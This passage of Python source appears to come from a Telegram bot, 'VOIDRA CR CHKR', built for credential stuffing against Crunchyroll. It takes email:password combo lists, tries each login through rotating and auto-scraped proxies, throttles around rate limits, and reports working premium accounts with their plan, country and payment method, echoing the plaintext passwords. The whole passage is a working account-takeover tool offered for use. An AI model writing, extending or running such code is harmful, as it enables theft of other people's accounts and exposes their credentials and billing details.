                    last_err = "Timeout"
                    proxy_tries += 1
                except RuntimeError as e:
                    self.proxy_rotations += 1
                    await self.pool.report_failure(proxy_url)
                    last_err = str(e)
                    proxy_tries += 1
                except (aiohttp.ClientError, OSError) as e:
                    self.proxy_rotations += 1
                    if isinstance(e, aiohttp.ClientHttpProxyError):
                        await self.pool.report_auth_reject(proxy_url, f"handshake: {type(e).__name__}")
                    else:
                        await self.pool.report_failure(proxy_url)
                    last_err = f"Connection error: {type(e).__name__}"
                    proxy_tries += 1
            return None, f"All proxies exhausted ({last_err})"
        else:
            last_err = None
            for attempt in range(1, self.max_retries + 1):
                if self._stop:
                    return None, "Stopped"
                try:
                    async with session.request(method, url, headers=headers, data=data,
                                               allow_redirects=False) as resp:
                        text = await resp.text()
                        if resp.status in RETRYABLE_STATUS:
                            self.proxy_rotations += 1
                            if attempt < self.max_retries:
                                await asyncio.sleep(min(1.5 ** attempt, 5))
                                continue
                            return None, f"HTTP {resp.status} after retries"
                        return text, None
                except asyncio.TimeoutError:
                    last_err = "Timeout"
                    if attempt < self.max_retries:
                        await asyncio.sleep(min(1.5 ** attempt, 5))
                        continue
                except (aiohttp.ClientError, OSError) as e:
                    last_err = f"Connection error: {type(e).__name__}"
                    if attempt < self.max_retries:
                        await asyncio.sleep(min(1.5 ** attempt, 5))
                        continue
            return None, f"Direct connection retries exhausted ({last_err})"

    async def _safe(self, method, url, headers, data=None, use_proxy=True):
        try:
            return await self._req(method, url, headers, data, use_proxy)
        except Exception as e:
            if str(e) == "Stopped":
                raise
            return None, str(e)

    async def get_token(self):
        headers = dict(_AUTH_HEADERS, **{"ETP-Anonymous-ID": self.etp_id})
        data = (f"grant_type=password&username={quote(self.username)}"
                f"&password={quote(self.password)}&scope=offline_access"
                f"&client_id={CLIENT_ID}&client_secret={CLIENT_SECRET}"
                f"&device_type=ADITYA&device_id={self.device_id}"
                f"&device_name=ADITYA_1SIPTEA")
        text, err = await self._safe("POST", AUTH_URL, headers, data)
        if err:
            return False, err if is_proxy_error(err) else f"Request failed: {err}"
        if 'access_token":"ey' in text:
            try:
                self.access_token = json.loads(text)['access_token']
            except Exception:
                m = re.search(r'"access_token":"([^"]+)"', text)
                self.access_token = m.group(1) if m else None
            if self.access_token:
                return True, "Token obtained"
            return False, "Token parse failed"
        if any(x in text for x in ["invalid_grant", "invalid_credentials"]):
            return False, "Invalid credentials"
        if "force_password_reset" in text:
            return False, "Password reset required"
        return False, f"Auth failed ({text[:80]})"

    async def get_account_info(self):
        if not self.access_token:
            return False, "No token"
        headers = dict(_BROWSER_HEADERS, authorization=f"Bearer {self.access_token}")
        text, err = await self._safe("GET", MULTIPROFILE_URL, headers)
        if err:
            return False, err if is_proxy_error(err) else f"Failed: {err}"
        return True, {}

    async def get_full_account_info(self):
        if not self.access_token:
            return False, "No token"
        headers = dict(_WWW_ME_HEADERS, authorization=f"Bearer {self.access_token}")
        text, err = await self._safe("GET", WWW_ME_URL, headers)
        if err:
            return False, err if is_proxy_error(err) else f"Failed: {err}"
        d = text
        m = re.search(r'external_id":"([^"]+)"', d)
        self.external_id = m.group(1) if m else None
        ev = re.search(r'"email_verified":(\w+)', d)
        ev = ev.group(1) == "true" if ev else False
        m2 = re.search(r'"account_id":"([^"]+)"', d)
        self.account_id = m2.group(1) if m2 else None
        m3 = re.search(r'username":"([^"]+)"', d)
        self.crunchy_username = m3.group(1) if m3 else self.username
        return True, {'email_verified': ev, 'username': self.crunchy_username}

    async def get_benefits(self):
        if not self.access_token or not self.external_id:
            return False, "No token/id"
        url = BENEFITS_URL.format(external_id=self.external_id)
        headers = dict(_BENEFITS_HEADERS, authorization=f"Bearer {self.access_token}")
        text, err = await self._safe("GET", url, headers)
        if err:
            return False, err if is_proxy_error(err) else f"Failed: {err}"
        d = text
        if any(x in d for x in ["subscription.not_found",
                                 '"subscription_country":""', '"total":0',
                                 "Subscription Not Found"]):
            return False, "No subscription"
        cc = re.search(r'"subscription_country":"([^"]+)"', d)
        cc = cc.group(1) if cc else ""
        if not cc:
            return False, "No country"
        ms = re.search(r'benefit":"concurrent_streams\.(\d+)"', d)
        ms = ms.group(1) if ms else "0"
        pm = re.search(r'"source":"([^"]+)"', d)
        pm = pm.group(1) if pm else "Unknown"
        return True, {'country_code': cc, 'max_streams': ms, 'payment_method': pm}

    async def get_subscription_v3(self):
        if not self.access_token or not self.account_id:
            return False, "No token/id"
        url = SUBS_V3_URL.format(account_id=self.account_id)
        headers = dict(_BENEFITS_HEADERS, authorization=f"Bearer {self.access_token}")
        text, err = await self._safe("GET", url, headers)
        if err:
            return False, err if is_proxy_error(err) else f"Failed: {err}"
        d = text
        sku = re.search(r'"sku":"([^"]+)"', d)
        sku = sku.group(1) if sku else "unknown"
        exp = re.search(r'"expiration_date":"([^"]+)T', d)
        exp = exp.group(1) if exp else "Unknown"
        ar = re.search(r'"auto_renew":(\w+)', d)
        ar = ar.group(1) == "true" if ar else False
        return True, {'sku': sku, 'expiry': exp, 'auto_renew': ar}

    @staticmethod
    def translate_country(cc):
        return COUNTRY_MAP.get(cc, cc)

    @staticmethod
    def translate_plan(streams, sku):
        return PLAN_MAP.get(streams, sku)

    async def _retry_post_auth(self, func, *args):
        last_error = None
        for attempt in range(1, self.post_auth_retries + 1):
            if self._stop:
                raise asyncio.CancelledError("Stopped")
            success, result = await func(*args)
            if success:
                return True, result
            error_str = str(result) if result else ""
            if is_transient_error(error_str):
                last_error = error_str
                if attempt < self.post_auth_retries:
                    if "token" in error_str.lower():
                        token_ok, token_msg = await self.get_token()
                        if not token_ok:
                            return False, f"Token refresh failed: {token_msg}"
                    await asyncio.sleep(min(1.5 ** attempt, 5))
                    continue
            return False, result
        return False, f"Retries exhausted: {last_error}"

    async def check_account(self):
        d = {'email': self.username, 'password': self.password,
             'email_verified': False, 'username': self.username,
             'plan': 'Unknown', 'plan_base': 'N/A', 'country': 'Unknown',
             'expiry': 'None', 'auto_renew': False, 'max_streams': '0',
             'payment_method': 'Unknown', 'proxy_rotations': self.proxy_rotations,
             'fail_reason': ''}
        s, m = await self.get_token()
        if not s:
            d['fail_reason'] = m
            kind = 'PROXY_FAIL' if is_proxy_error(m) else 'FAIL'
            return kind, d, (self._fmt_proxy_fail(d) if kind == 'PROXY_FAIL' else self._fmt_fail(d))
        s, m = await self._retry_post_auth(self.get_account_info)
        if not s:
            d['fail_reason'] = m if isinstance(m, str) else "Account info failed"
            kind = 'PROXY_FAIL' if is_proxy_error(d['fail_reason']) else 'FAIL'
            return kind, d, (self._fmt_proxy_fail(d) if kind == 'PROXY_FAIL' else self._fmt_fail(d))
        s, info = await self._retry_post_auth(self.get_full_account_info)
        if not s:
            d['fail_reason'] = info if isinstance(info, str) else "Full account failed"
            kind = 'PROXY_FAIL' if is_proxy_error(d['fail_reason']) else 'FAIL'
            return kind, d, (self._fmt_proxy_fail(d) if kind == 'PROXY_FAIL' else self._fmt_fail(d))
        d['email_verified'] = info['email_verified']
        d['username'] = info.get('username', self.username)
        s, benefits = await self._retry_post_auth(self.get_benefits)
        if not s:
            d['fail_reason'] = benefits if isinstance(benefits, str) else "Benefits failed"
            if is_proxy_error(d['fail_reason']):
                return 'PROXY_FAIL', d, self._fmt_proxy_fail(d)
            if "No subscription" in str(d['fail_reason']):
                return 'FREE', d, self._fmt_free(d)
            return 'FAIL', d, self._fmt_fail(d)
        d['country'] = self.translate_country(benefits['country_code'])
        d['max_streams'] = benefits['max_streams']
        d['payment_method'] = benefits.get('payment_method', 'Unknown')
        s, sub = await self._retry_post_auth(self.get_subscription_v3)
        if not s:
            d['plan'] = self.translate_plan(benefits['max_streams'], 'unknown')
            d['plan_base'] = 'N/A'
            d['expiry'] = 'Unknown'
            d['auto_renew'] = False
        else:
            d['plan'] = self.translate_plan(benefits['max_streams'], sub['sku'])
            d['plan_base'] = sub['sku']
            d['expiry'] = sub['expiry']
            d['auto_renew'] = sub['auto_renew']
        return 'HIT', d, self._fmt_hit(d)

    def _fmt_hit(self, d):
        rot = f"\n🔄 Rotations: {self.proxy_rotations}" if self.proxy_rotations else ""
        acc = escape_html(f"{d['email']}:{d['password']}")
        return (f"✅ <b>HIT - Premium Account</b>\n\n"
                f"<b>Account ➜</b> <code>{acc}</code>\n\n"
                f"<b>Response ➜</b> Premium(Hit)\n"
                f"<b>Plan ➜</b> {escape_html(d['plan'])}\n\n"
                f"> Max Stream ➜ {escape_html(d['max_streams'])}\n"
                f"> Next Billing Date ➜ {escape_html(d['expiry'])}\n"
                f"> Auto Renew ➜ {'YES' if d['auto_renew'] else 'NO'}\n"
                f"> Expiry ➜ {escape_html(d['expiry'])}\n"
                f"> Country ➜ {escape_html(d['country'])}\n"
                f"> Payment Method ➜ {escape_html(d['payment_method'])}\n"
                f"> Plan Base ➜ {escape_html(d['plan_base'])}\n"
                f"> User ➜ {escape_html(d['username'])}\n"
                f"> Email Verified ➜ {'YES' if d['email_verified'] else 'NO'}\n\n"
                f"<b>Made By ➜</b> @Voidra{rot}")

    def _fmt_free(self, d):
        rot = f"\n🔄 Rotations: {self.proxy_rotations}" if self.proxy_rotations else ""
        acc = escape_html(f"{d['email']}:{d['password']}")
        return (f"❎ <b>FREE - No Premium</b>\n\n"
                f"<b>Account ➜</b> <code>{acc}</code>\n\n"
                f"<b>Response ➜</b> Free\n"
                f"<b>Plan ➜</b> No Subscription\n\n"
                f"> User ➜ {escape_html(d['username'])}\n"
                f"> Email Verified ➜ {'YES' if d['email_verified'] else 'NO'}\n"
                f"> Status ➜ FREE TIER ONLY\n\n"
                f"<b>Made By ➜</b> @Voidra{rot}")

    def _fmt_fail(self, d):
        rot = f"\n🔄 Rotations: {self.proxy_rotations}" if self.proxy_rotations else ""
        acc = escape_html(f"{d['email']}:{d['password']}")
        return (f"❌ <b>FAIL - Invalid</b>\n\n"
                f"<b>Account ➜</b> <code>{acc}</code>\n\n"
                f"<b>Response ➜</b> Fail\n"
                f"<b>Reason ➜</b> {escape_html(d.get('fail_reason', 'Unknown'))}\n\n"
                f"<b>Made By ➜</b> @Voidra{rot}")

    def _fmt_proxy_fail(self, d):
        rot = f"\n🔄 Rotations: {self.proxy_rotations}" if self.proxy_rotations else ""
        acc = escape_html(f"{d['email']}:{d['password']}")
        return (f"🔴 <b>PROXY FAIL</b>\n\n"
                f"<b>Account ➜</b> <code>{acc}</code>\n\n"
                f"<b>Reason ➜</b> {escape_html(d.get('fail_reason', 'Unknown'))}\n\n"
                f"<b>Made By ➜</b> @Voidra{rot}")

    def fmt_hit_txt(self, d):
        return (f"Account ➜ {d['email']}:{d['password']}\nResponse: Premium(Hit)\n"
                f"Plan: {d['plan']}\nMax Stream: {d['max_streams']}\n"
                f"Next Billing Date: {d['expiry']}\nAuto Renew: {'YES' if d['auto_renew'] else 'NO'}\n"
                f"Expiry: {d['expiry']}\nCountry: {d['country']}\n"
                f"Payment Method: {d['payment_method']}\nPlan Base: {d['plan_base']}\n"
                f"User: {d['username']}\nEmail Verified: {'YES' if d['email_verified'] else 'NO'}")

    def fmt_free_txt(self, d):
        return (f"Account ➜ {d['email']}:{d['password']}\nResponse: Free\n"
                f"Plan: No Subscription\nUser: {d['username']}\n"
                f"Email Verified: {'YES' if d['email_verified'] else 'NO'}")

    def fmt_fail_txt(self, d):
        return (f"Account ➜ {d['email']}:{d['password']}\nResponse: Fail\n"
                f"Reason: {d.get('fail_reason', 'Unknown')}")

    def fmt_proxy_fail_txt(self, d):
        return (f"Account ➜ {d['email']}:{d['password']}\nResponse: Proxy Fail\n"
                f"Reason: {d.get('fail_reason', 'Unknown')}")


# ==================== CONCURRENCY ====================
class ConcurrencyController:
    def __init__(self, initial: int):
        self._limit = max(ADAPTIVE_MIN_CONCURRENCY, min(initial, ADAPTIVE_MAX_CONCURRENCY))
        self._sem = asyncio.BoundedSemaphore(self._limit)
        self._lock = asyncio.Lock()
        self._recent_429 = 0
        self._window_start = time.monotonic()
        self._cooldown_until = 0.0

    async def acquire(self, timeout: float = 30.0):
        now = time.monotonic()
        if now < self._cooldown_until:
            await asyncio.sleep(self._cooldown_until - now)
        try:
            await asyncio.wait_for(self._sem.acquire(), timeout=timeout)
            return True
        except asyncio.TimeoutError:
            return False

    def release(self):
        try:
            self._sem.release()
        except ValueError:
            pass

    async def note_429(self):
        async with self._lock:
            now = time.monotonic()
            if now - self._window_start > 10:
                self._recent_429 = 0
                self._window_start = now
            self._recent_429 += 1
            if self._recent_429 >= COOLDOWN_429_TRIGGER:
                self._cooldown_until = now + COOLDOWN_429_PAUSE
                self._recent_429 = 0
                self._window_start = now

    async def note_healthy(self):
        async with self._lock:
            self._recent_429 = 0


# ==================== PROXY TEST ====================
_PROXY_TEST_TIMEOUT = None


def _proxy_test_timeout() -> aiohttp.ClientTimeout:
    global _PROXY_TEST_TIMEOUT
    if _PROXY_TEST_TIMEOUT is None:
        _PROXY_TEST_TIMEOUT = aiohttp.ClientTimeout(
            total=PROXY_TEST_TIMEOUT_TOTAL, connect=PROXY_TEST_TIMEOUT_CONNECT,
            sock_read=PROXY_TEST_TIMEOUT_TOTAL)
    return _PROXY_TEST_TIMEOUT


async def _proxy_test_once(session: aiohttp.ClientSession, proxy_url: str) -> str:
    saw407 = False
    timed_out = False
    for url, headers in PROXY_TEST_ENDPOINTS:
        try:
            async with await request_via_proxy("GET", url, proxy_url,
                                               headers=headers,
                                               timeout=_proxy_test_timeout()) as resp:
                if resp.status == 407:
                    saw407 = True
                    continue
                if resp.status < 400:
                    return "ok"
        except asyncio.TimeoutError:
            timed_out = True
            break
        except aiohttp.ClientHttpProxyError:
            saw407 = True
            continue
        except (aiohttp.ClientError, OSError, RuntimeError):
            continue
    if timed_out:
        return "timeout"
    if saw407:
        return "auth407"
    return "unreachable"


async def _raw_proxy_test_detail(session: aiohttp.ClientSession, proxy_url: str) -> str:
    states = []
    saw_auth407 = False
    for attempt in range(1, PROXY_TEST_ATTEMPTS + 1):
        state = await _proxy_test_once(session, proxy_url)
        states.append(state)
        if state == "ok":
            return "ok"
        if state == "auth407":
            saw_auth407 = True
        await asyncio.sleep(PROXY_TEST_ATTEMPT_DELAY)
    if saw_auth407:
        return "auth407"
    if "timeout" in states:
        return "timeout"
    return "unreachable"


async def _raw_proxy_test(session: aiohttp.ClientSession, proxy_url: str) -> bool:
    return await _raw_proxy_test_detail(session, proxy_url) == "ok"


async def test_proxy_health(proxy_url: str) -> bool:
    session = await get_aio_session()
    return await _raw_proxy_test(session, proxy_url)


async def fetch_exit_ip(proxy_url: str) -> Optional[str]:
    for url, parser in IP_ECHO_SERVICES:
        try:
            async with await request_via_proxy("GET", url, proxy_url,
                                               timeout=_proxy_test_timeout()) as resp:
                if resp.status == 200:
                    return parser(await resp.json(content_type=None))
        except Exception:
            continue
    return None


def mask_proxy(proxy):
    return re.sub(r'(://[^:]+:)[^@]+(@)', r'\1***\2', proxy)


async def _reply(update: Update, text: str, **kwargs):
    if update.effective_message:
        return await safe_reply_text(update.effective_message, text, **kwargs)
    return None


# ==================== PROXY PARSER ====================
_PROXY_SCHEMES = ("socks5h://", "socks5://", "socks4a://", "socks4://",
                  "https://", "http://")
_FREE_MAIL_HOSTS = ("gmail.com", "googlemail.com", "yahoo.com", "yahoo.",
                    "hotmail.com", "outlook.com", "live.com", "msn.com",
                    "aol.com", "protonmail.com", "proton.me", "icloud.com",
                    "me.com", "gmx.", "yandex.", "mail.ru", "zoho.com",
                    "tutanota.com", "fastmail.com", "rediffmail.com")


def _looks_like_host(h: str) -> bool:
    if not h:
        return False
    if re.fullmatch(r"[0-9]{1,3}(\.[0-9]{1,3}){3}", h):
        return True
    return bool(re.fullmatch(r"[A-Za-z0-9]([A-Za-z0-9\-]*[A-Za-z0-9])?"
                             r"(\.[A-Za-z0-9]([A-Za-z0-9\-]*[A-Za-z0-9])?)*", h))


def _valid_port(p: str) -> bool:
    return p.isdigit() and 1 <= int(p) <= 65535


def _is_freemail_host(h: str) -> bool:
    hl = h.lower().rstrip(".")
    return any(hl == d.rstrip(".") or hl.endswith("." + d.rstrip("."))
               for d in _FREE_MAIL_HOSTS)


def parse_proxy_input(raw: str) -> Optional[str]:
    line = raw.strip()
    if not line:
        return None
    low = line.lower()
    line = line.strip("\"'`").strip()
    for scheme in _PROXY_SCHEMES:
        if low.startswith(scheme):
            rest = line[len(scheme):]
            if "@" in rest:
                cred, _, hostpart = rest.rpartition("@")
                hp = hostpart.split(":")
                if (len(hp) == 2 and _valid_port(hp[1]) and hp[0]
                        and _looks_like_host(hp[0])):
                    return line
                return None
            hp = rest.split(":")
            if len(hp) == 2 and _valid_port(hp[1]) and hp[0] and _looks_like_host(hp[0]):
                return line
            return None
    if "@" in line:
        cred, _, hostpart = line.rpartition("@")
        hp = hostpart.split(":")
        if (len(hp) == 2 and _valid_port(hp[1]) and hp[0]
                and _looks_like_host(hp[0]) and ":" in cred
                and not _is_freemail_host(hp[0])):
            return f"http://{cred}@{hostpart}"
    parts = line.split(":")
    if len(parts) == 2 and _valid_port(parts[1]) and _looks_like_host(parts[0]):
        if _is_freemail_host(parts[0]):
            return None
        return f"http://{line}"
    if len(parts) == 4 and _valid_port(parts[1]) and _looks_like_host(parts[0]):
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 4 and _valid_port(parts[3]) and _looks_like_host(parts[2]):
        return f"http://{parts[0]}:{parts[1]}@{parts[2]}:{parts[3]}"
    return None


def extract_combos(text: str) -> List[Tuple[str, str]]:
    pattern = re.compile(r'([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})\s*:\s*([^\s|]+)')
    matches = pattern.findall(text)
    combos = []
    for email, password in matches:
        password = password.strip().split('|')[0].strip()
        if ' ' in password:
            password = password.split()[0]
        combos.append((email, password))
    return combos


def is_email_pass_line(line: str) -> bool:
    pattern = re.compile(r'^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\s*:\s*[^\s|]+')
    return bool(pattern.match(line.strip()))


async def download_file_with_retries(ctx, file_id, timeout=900, retries=DOWNLOAD_RETRIES):
    last_exception = None
    for attempt in range(1, retries + 1):
        try:
            file = await ctx.bot.get_file(file_id, read_timeout=timeout, connect_timeout=30)
            content = await file.download_as_bytearray()
            try:
                return content.decode('utf-8')
            except UnicodeDecodeError:
                return content.decode('latin-1', errors='replace')
        except (TimedOut, Exception) as e:
            logger.warning(f"Download attempt {attempt} failed: {e}")
            last_exception = e
            if attempt < retries:
                await asyncio.sleep(2 ** attempt)
    raise last_exception if last_exception else Exception("Download failed")


# ==================== DATABASE ====================
def init_database():
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cur.execute('''CREATE TABLE IF NOT EXISTS users (
            user_id INTEGER PRIMARY KEY, username TEXT DEFAULT 'Unknown',
            total_checked INTEGER DEFAULT 0, total_hits INTEGER DEFAULT 0,
            total_free INTEGER DEFAULT 0, total_fail INTEGER DEFAULT 0,
            total_proxy_fail INTEGER DEFAULT 0)''')
        for col in [("proxy_list", "TEXT DEFAULT '[]'"), ("threads", "INTEGER DEFAULT 100")]:
            try:
                cur.execute(f"ALTER TABLE users ADD COLUMN {col[0]} {col[1]}")
            except Exception:
                pass
        cur.execute('''CREATE TABLE IF NOT EXISTS admin_proxy (id INTEGER PRIMARY KEY, proxy_list TEXT DEFAULT '[]')''')
        cur.execute('''CREATE TABLE IF NOT EXISTS admin_config (key TEXT PRIMARY KEY, value TEXT)''')
        conn.commit()
        conn.close()


def load_all_user_proxies():
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        try:
            cur.execute("SELECT user_id, proxy_list FROM users WHERE proxy_list IS NOT NULL AND proxy_list != '[]'")
            rows = cur.fetchall()
        except Exception:
            rows = []
        conn.close()
    for uid, proxy_json in rows:
        try:
            proxies = json.loads(proxy_json)
            if proxies:
                user_proxies[uid] = proxies
        except Exception:
            pass


def get_admin_proxies() -> List[str]:
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        try:
            cur.execute("SELECT proxy_list FROM admin_proxy WHERE id=1")
            row = cur.fetchone()
            if row:
                return json.loads(row[0])
        except Exception:
            pass
        finally:
            conn.close()
    return []


def set_admin_proxies(proxies: List[str]):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cur.execute("INSERT OR REPLACE INTO admin_proxy (id, proxy_list) VALUES (1, ?)", (json.dumps(proxies),))
        conn.commit()
        conn.close()


def ensure_user_in_db(user_id: int, username: str = "Unknown"):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cur.execute('INSERT OR IGNORE INTO users (user_id, username) VALUES (?, ?)', (user_id, username))
        conn.commit()
        conn.close()


def load_user_from_db(uid):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cols = None
        row = None
        try:
            cur.execute('SELECT * FROM users WHERE user_id=?', (uid,))
            row = cur.fetchone()
            cols = [d[0] for d in cur.description] if cur.description else None
        except Exception:
            row = None
        conn.close()
        if row and cols:
            d = dict(zip(cols, row))
            proxies = json.loads(d.get('proxy_list', '[]'))
            return {'user_id': d['user_id'], 'username': d.get('username', '?'),
                    'total_checked': d.get('total_checked', 0), 'total_hits': d.get('total_hits', 0),
                    'total_free': d.get('total_free', 0), 'total_fail': d.get('total_fail', 0),
                    'total_proxy_fail': d.get('total_proxy_fail', 0), 'proxies': proxies}
        return None


def save_user_proxies(uid, proxies):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        proxy_json = json.dumps(proxies)
        cur.execute('INSERT OR REPLACE INTO users (user_id, proxy_list) VALUES (?, ?)', (uid, proxy_json))
        conn.commit()
        conn.close()


def update_user_stats(uid, hit=0, free=0, fail=0, proxy_fail=0):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cur.execute('''UPDATE users SET total_checked=total_checked+?,total_hits=total_hits+?,
            total_free=total_free+?,total_fail=total_fail+?,total_proxy_fail=total_proxy_fail+?
            WHERE user_id=?''',
                    (hit + free + fail + proxy_fail, hit, free, fail, proxy_fail, uid))
        conn.commit()
        conn.close()


def get_all_user_ids() -> List[int]:
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        try:
            cur.execute("SELECT user_id FROM users")
            rows = cur.fetchall()
        except Exception:
            rows = []
        conn.close()
    return [row[0] for row in rows]


def get_admin_config(key: str) -> Optional[str]:
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        try:
            cur.execute("SELECT value FROM admin_config WHERE key=?", (key,))
            row = cur.fetchone()
            if row:
                return row[0]
        except Exception:
            pass
        finally:
            conn.close()
    return None


def set_admin_config(key: str, value: str):
    with db_lock:
        conn = sqlite3.connect(DB_FILE)
        cur = conn.cursor()
        cur.execute("INSERT OR REPLACE INTO admin_config (key, value) VALUES (?, ?)", (key, value))
        conn.commit()
        conn.close()


init_database()
load_all_user_proxies()

bot_enabled_str = get_admin_config('bot_enabled')
BOT_ENABLED = True if bot_enabled_str is None else bot_enabled_str.lower() == 'true'


def get_effective_proxies(user_id: int) -> List[str]:
    if user_id not in user_proxies:
        data = load_user_from_db(user_id)
        if data and data.get('proxies'):
            user_proxies[user_id] = data['proxies']
    personal = user_proxies.get(user_id, [])
    if personal:
        return personal
    return get_admin_proxies()


def is_using_admin_proxy(user_id: int) -> bool:
    return not user_proxies.get(user_id) and bool(get_admin_proxies())


def get_max_retries(user_id: int) -> int:
    return MAX_RETRIES_ADMIN if is_using_admin_proxy(user_id) else MAX_RETRIES


def is_user_check_busy(uid: int) -> bool:
    if user_bulk_active.get(uid):
        return True
    pending_ts = user_pending_detect.get(uid)
    if pending_ts and (time.time() - pending_ts) < PENDING_DETECT_TIMEOUT:
        return True
    return False


async def error_handler(update, ctx):
    tb = "".join(traceback.format_exception(None, ctx.error, ctx.error.__traceback__))
    logger.error(f"Update error: {tb}")
    if update and hasattr(update, 'effective_message') and update.effective_message:
        try:
            await safe_reply_text(update.effective_message, "❌ An error occurred. Please try again.")
        except Exception:
            pass


def require_channel(func):
    async def wrapper(update, ctx):
        uid = update.effective_user.id
        if uid in admin_ids:
            return await func(update, ctx)
        if not BOT_ENABLED:
            if update.callback_query:
                await update.callback_query.answer("Bot is currently off.", show_alert=True)
            else:
                await safe_send_message(ctx.bot, update.effective_chat.id,
                                        "🛠 Bot is currently under maintenance.")
            return
        return await func(update, ctx)
    return wrapper


# ==================== BULK CHECK ENGINE ====================
async def run_combos_check(update, ctx, combos, uid):
    proxies = get_effective_proxies(uid)
    max_ret = get_max_retries(uid)
    pool = await get_proxy_pool(uid) if proxies else None

    stop_ev = asyncio.Event()
    processed: Set[int] = set()
    user_tasks[uid] = {'event': stop_ev, 'checkers': [], 'pool': pool}
    user_bulk_active[uid] = True

    seen: Set[Tuple[str, str]] = set()
    unique_combos = []
    for c in combos:
        if c not in seen:
            seen.add(c)
            unique_combos.append(c)
    total = len(unique_combos)

    tracker = SpeedTracker()
    _speed_trackers[uid] = tracker

    start_txt = "🚀 Starting VOIDRA CR CHKR bulk check..."
    if pool is None:
        start_txt = "🌐 DIRECT MODE — no proxies set.\n\n🚀 Starting VOIDRA CR CHKR bulk check..."
    sm = await safe_send_message(ctx.bot, update.effective_chat.id, text=start_txt)
    hits, frees, fails, pfails = [], [], [], []
    requeue: List[Tuple[int, str, str]] = []
    checked = 0
    controller = ConcurrencyController(min(DEFAULT_THREADS, MAX_THREADS))

    async def updater():
        while not stop_ev.is_set() and checked < total:
            await asyncio.sleep(3.0)
            if stop_ev.is_set():
                break
            snap = (await pool.snapshot()) if pool else {"alive": 0, "dead": 0}
            elapsed = max(0.001, time.monotonic() - tracker.start_time)
            cps = checked / elapsed
            status = (
                "🚀 <b>VOIDRA CR CHKR — BULK</b>\n\n"
                f"✅ Hit: {len(hits)}\n"
                f"❎ Free: {len(frees)}\n"
                f"❌ Fail: {len(fails)}\n"
                f"🔴 PxyFail: {len(pfails)}\n"
                f"📦 Progress: {checked}/{total}\n"
                f"⚡ Speed: {cps:.1f}/s\n"
                + (f"🛡️ Proxies: {snap['alive']} alive / {snap['dead']} dead"
                   if pool else "🌐 Mode: DIRECT — no proxy")
                + (f"\n🔄 Requeue: {len(requeue)}" if requeue else "")
                + "\n\nUse /stop to cancel."
            )
            await safe_edit_message_text(ctx.bot, update.effective_chat.id,
                                         sm.message_id, status, parse_mode=ParseMode.HTML)

    updater_task = asyncio.create_task(updater())
    topup_task = (asyncio.create_task(_background_topup_loop(uid, pool, stop_ev))
                  if pool is not None else None)

    async def check_one(idx, email, password, attempt_num=1):
        nonlocal checked
        if stop_ev.is_set():
            return
        got = await controller.acquire(timeout=30.0)
        if not got or stop_ev.is_set():
            if not stop_ev.is_set():
                requeue.append((idx, email, password))
            return
        client = None
        t0 = time.monotonic()
        try:
            client = CrunchyrollClient(email, password, pool, max_retries=max_ret)
            user_tasks[uid]['checkers'].append(client)
            rt, details, report = await client.check_account()
            lat = time.monotonic() - t0
            tracker.record(rt, lat)
            if idx not in processed:
                checked += 1
                processed.add(idx)
            if rt == 'HIT':
                hits.append(client.fmt_hit_txt(details))
                update_user_stats(uid, hit=1)
                await controller.note_healthy()
                try:
                    await safe_send_message(ctx.bot, update.effective_chat.id,
                                            text=report, parse_mode=ParseMode.HTML)
                except Exception:
                    pass
            elif rt == 'FREE':
                frees.append(client.fmt_free_txt(details))
                update_user_stats(uid, free=1)
                await controller.note_healthy()
            elif rt == 'PROXY_FAIL':
                if attempt_num < 2 and not stop_ev.is_set():
                    requeue.append((idx, email, password))
                    tracker.record_requeue()
                else:
                    pfails.append(client.fmt_proxy_fail_txt(details))
                    update_user_stats(uid, proxy_fail=1)
            else:
                fails.append(client.fmt_fail_txt(details))
                update_user_stats(uid, fail=1)
                await controller.note_healthy()
        except asyncio.CancelledError:
            raise
        except Exception as e:
            if stop_ev.is_set():
                return
            checked += 1
            if is_proxy_error(str(e)) and attempt_num < 2:
                requeue.append((idx, email, password))
                tracker.record_requeue()
            else:
                fails.append(f"Account ➜ {email}:{password}\nResponse: Fail\nReason: {e}")
                update_user_stats(uid, fail=1)
        finally:
            controller.release()
            if client and client in user_tasks[uid]['checkers']:
                user_tasks[uid]['checkers'].remove(client)

    async def run_pass(combo_list, attempt_num):
        tasks = []
        for item in combo_list:
            if stop_ev.is_set():
                break
            if len(item) == 3:
                idx, e, p = item
            else:
                idx, (e, p) = item
            t = asyncio.create_task(check_one(idx, e, p, attempt_num))
            tasks.append(t)
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)

    try:
        await run_pass(list(enumerate(unique_combos)), 1)

        if requeue and not stop_ev.is_set():
            if pool is None:
                rq_copy = requeue[:]
                requeue.clear()
                await run_pass(rq_copy, 2)
            else:
                refill_rounds = 0
                while requeue and not stop_ev.is_set() and refill_rounds < REFILL_MAX_ROUNDS:
                    refill_rounds += 1
                    if await pool.all_dead():
                        await safe_edit_message_text(ctx.bot, update.effective_chat.id,
                            sm.message_id,
                            f"🔴 <b>All proxies exhausted</b> — auto-scraping fresh ones "
                            f"(round {refill_rounds}/{REFILL_MAX_ROUNDS})...\n"
                            f"📦 Remaining: {len(requeue)}",
                            parse_mode=ParseMode.HTML)
                        for _ in range(2):
                            if stop_ev.is_set() or not await pool.all_dead():
                                break
                            await asyncio.sleep(5)
                        if await pool.all_dead() and not stop_ev.is_set():
                            added = await live_refill_with_ui(ctx, update.effective_chat.id,
                                                              sm.message_id, uid, pool)
                            if added == 0:
                                break
                    else:
                        await safe_edit_message_text(ctx.bot, update.effective_chat.id,
                            sm.message_id,
